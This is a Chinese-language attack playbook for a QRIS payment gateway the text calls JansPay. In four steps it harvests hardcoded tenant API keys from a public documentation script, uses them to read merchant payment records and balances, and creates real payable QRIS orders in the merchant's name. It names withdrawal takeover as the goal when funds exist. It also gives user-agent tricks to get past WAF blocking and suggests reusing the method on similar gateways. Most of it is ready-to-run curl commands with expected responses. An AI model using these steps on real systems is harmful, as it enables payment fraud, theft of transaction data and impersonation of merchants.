## 前置条件
- 目标为 JansPay 系共享 QRIS 支付网关（指纹：/gateaway/* 业务 API、/portal/ 租户门户、/docs/ 文档、/admin/ 超管 SPA；返回体含 mode:"tenant_shared"）。
- 公网直连 HTTPS；无需账号/会话/Cookie。代理或 fake-ip DNS 环境务必 `--noproxy '*'`（或先解析真实 IP 再 `--resolve` 钉住），否则可能拿到代理壳/502。
- 带普通浏览器 UA，避免被前置网关按 curl 默认 UA 拦。

## STEP1 从公开文档脚本捞硬编码 Key
```bash
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
curl -sS --noproxy '*' -A "$UA" 'https://TARGET/docs/docs.js?v=17' -o docs.js
wc -c docs.js
grep -nE "(KEY|key|token)\s*=\s*['\"]js_[A-Za-z0-9]+" docs.js
# 命中形如：const DEMO_SANDBOX_KEY = 'js_<hex>';   （js_ 前缀即 JansPay 租户 API Key）
```
判据：docs.js 200 且可 grep 出 `js_` 前缀 32~48 位十六进制常量 = 拿到候选租户 Key（常见为 Demo/Sandbox 租户）。

## STEP2 只读验活 + 确认租户身份/资金面
```bash
KEY='js_xxxxxxxx'   # STEP1 取到
curl -sS --noproxy '*' -A "$UA" 'https://TARGET/gateaway/payments' \
  -H "Authorization: Bearer $KEY"
```
判据（成功）：
- 200 `{"success":true,"data":{"summary":{"total_payments":N},"balance":{"balance":..,"locked":..,"available":..},"mode":"tenant_shared","payments":[{id,tenant_id,amount,fee,ref,note,qr_string,checkout_url,webhook_status,status},...]}}`
- 记录 `payments[].tenant_id` —— 即 Key 所属租户。
- `balance.available == 0` 说明该租户无入账，后续 withdrawals/代付不可达（详见 STEP4）。

## STEP3 证明可冒用商户入金面（建真实可付 QRIS 单）
```bash
curl -sS --noproxy '*' -A "$UA" -X POST 'https://TARGET/gateaway/qris/create' \
  -H "Authorization: Bearer $KEY" -H 'Content-Type: application/json' \
  -d '{"amount":1000,"ref":"REXX-DEMO-1"}'
```
成功返回：`{"success":true,"message":"QRIS created successfully (shared PG)","data":{"payment_id":"pay_<hex>","amount":1271,"credit_amount":1000,"qr_string":"00020101021226610016ID.CO.SHOPEE...","checkout_url":"https://TARGET/pay/pay_<hex>","mode":"tenant_shared"}}`
→ amount 含手续费（示例 1000→1271），qr_string 为真实 QRIS 串、checkout_url 可打开付款 = 可冒用该商户入金面收款。
查单：
```bash
curl -sS --noproxy '*' -A "$UA" -X POST 'https://TARGET/gateaway/payment/check' \
  -H "Authorization: Bearer $KEY" -H 'Content-Type: application/json' \
  -d '{"payment_id":"pay_<hex>"}'
# → {"success":true,"data":{"paid":false,"payment":{"status":"pending"}}}
```

## STEP4 负面/边界对照（必做，防止把匿名默认行为当成漏洞）
```bash
curl -sS --noproxy '*' -A "$UA" 'https://TARGET/gateaway/payments' -H "Authorization: Bearer js_<REDACTED>"
# 期望：401 {"success":false,"message":"Unauthorized: API key invalid"}  → 证明 STEP2/3 的成功来自该 Key 而非匿名默认
```
- 出款（withdrawals）前置：该租户 `balance.available > 0`。余额为 0 时走不到代付/提现；Demo/Sandbox 租户通常恒为 0，此时只能定 medium（入金面冒用 + 交易明细读取），不能报“资金面接管”。若同一 Key 对应的租户在生产有真实入账，则等同租户资金面接管。

## 失败常见原因
- 走代理/fake-ip DNS：拿到 502 或代理错误页 → 加 `--noproxy '*'`。
- curl 默认 UA 被 WAF/前置网关拒（403/空响应）→ 换浏览器 UA。
- Key 已轮换失效 → 401 `API key invalid`；重拉最新 docs.js（注意 docs.js 有版本参数 ?v=N，试 v= 递增）。
- 建单返回 4xx：可能金额低于该通道 minAmount（先看 /docs 或 payments 里历史最小 amount 校准）或商户被限流。

## 同类目标延伸
- 结构类似的收单网关（如另一家 QRIS 收单 SaaS 用页面写死 embedToken 的 /v4/embed/* 面）可套同一打法：先在公开前端/文档脚本捞固定 token，再只读验活 → 建单证明冒用 → 阴性对照。